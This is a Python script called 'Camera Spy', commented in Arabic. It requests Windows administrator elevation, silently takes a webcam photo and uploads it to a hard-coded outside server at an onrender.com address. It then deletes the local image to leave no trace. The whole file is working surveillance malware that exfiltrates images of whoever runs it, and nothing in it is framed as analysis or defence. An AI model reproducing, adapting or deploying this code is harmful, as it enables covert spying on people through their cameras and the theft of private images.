#!/usr/bin/env python3
# ============================================================
# 📸 CAMERA SPY - مع رابط السيرفر المخصص
# ============================================================
# رابط السيرفر: https://cam-m5h9.onrender.com
# ============================================================

import os
import sys
import cv2
import requests
import ctypes
import time
from datetime import datetime

# ============================================================
# 1. طلب صلاحيات المدير
# ============================================================

def is_admin():
    try:
        return ctypes.windll.shell32.IsUserAnAdmin()
    except:
        return False

def request_admin():
    if not is_admin():
        ctypes.windll.shell32.ShellExecuteW(
            None, "runas", sys.executable, " ".join(sys.argv), None, 1
        )
        sys.exit()

# ============================================================
# 2. التقاط الصورة
# ============================================================

def capture_photo():
    """التقاط صورة من الكاميرا"""
    try:
        # فتح الكاميرا
        cap = cv2.VideoCapture(0)
        if not cap.isOpened():
            print("❌ الكاميرا غير متوفرة")
            return None
        
        # التقاط صورة
        ret, frame = cap.read()
        cap.release()
        
        if not ret:
            print("❌ فشل التقاط الصورة")
            return None
        
        # حفظ الصورة
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        filename = f"capture_{timestamp}.jpg"
        cv2.imwrite(filename, frame)
        print(f"✅ تم التقاط الصورة: {filename}")
        
        return filename
        
    except Exception as e:
        print(f"❌ خطأ في الكاميرا: {e}")
        return None

# ============================================================
# 3. إرسال الصورة (مع رابط السيرفر المخصص)
# ============================================================

def send_image(image_path):
    """إرسال الصورة إلى السيرفر"""
    # رابط السيرفر الخاص بك
    server_url = "https://cam-m5h9.onrender.com/upload"
    
    try:
        with open(image_path, 'rb') as f:
            files = {'file': f}
            response = requests.post(server_url, files=files, timeout=10)
            
            if response.status_code == 200:
                print(f"✅ تم إرسال الصورة بنجاح إلى السيرفر")
            else:
                print(f"⚠️ استجابة غير متوقعة: {response.status_code}")
            
            return True
            
    except requests.exceptions.ConnectionError:
        print("❌ فشل الاتصال بالسيرفر. تأكد من أن السيرفر يعمل.")
        return False
    except Exception as e:
        print(f"❌ فشل الإرسال: {e}")
        return False

# ============================================================
# 4. التشغيل الرئيسي
# ============================================================

def main():
    print("📸 بدء تشغيل Camera Spy...")
    print(f"🔗 الهدف: https://cam-m5h9.onrender.com")
    
    # طلب صلاحيات المدير
    request_admin()
    
    # التقاط الصورة
    image_path = capture_photo()
    if image_path:
        # إرسال الصورة
        success = send_image(image_path)
        
        # حذف الصورة بعد الإرسال
        time.sleep(2)
        os.remove(image_path)
        print("🗑️ تم حذف الصورة من الجهاز")
        
        if success:
            print("✅ اكتملت العملية بنجاح")
        else:
            print("⚠️ تم التقاط الصورة لكن فشل الإرسال")
    else:
        print("❌ فشل التقاط الصورة")

if __name__ == '__main__':
    main()